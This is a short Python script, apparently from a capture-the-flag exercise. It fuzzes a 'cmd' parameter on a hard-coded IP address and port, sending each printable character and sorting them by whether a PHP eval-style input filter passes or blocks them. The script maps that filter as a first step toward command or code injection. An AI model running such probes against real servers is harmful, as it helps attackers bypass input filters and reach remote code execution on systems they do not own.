import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def probe(v):
    url=T+"?cmd="+urllib.parse.quote(v, safe="")
    try:
        r=urllib.request.urlopen(url, timeout=20)
        b=r.read()
    except Exception as e:
        return -1, b"ERR"
    return len(b), b.split(b"?>")[-1]

passed=[]; blocked=[]
for c in range(32,127):
    ch=chr(c)
    for suffix in ("?",):
        v=ch+"?"+ch
        n,t=probe(v)
        if n==80: passed.append(ch)
        else: blocked.append((ch,n,t[:12]))
print("PASSED (len=80, eval-parsed):", "".join(passed))
print()
print("BLOCKED (%d):"%len(blocked))
for ch,n,t in blocked:
    print(f"   {ch!r} ord={ord(ch):3d} len={n} tail={t!r}")
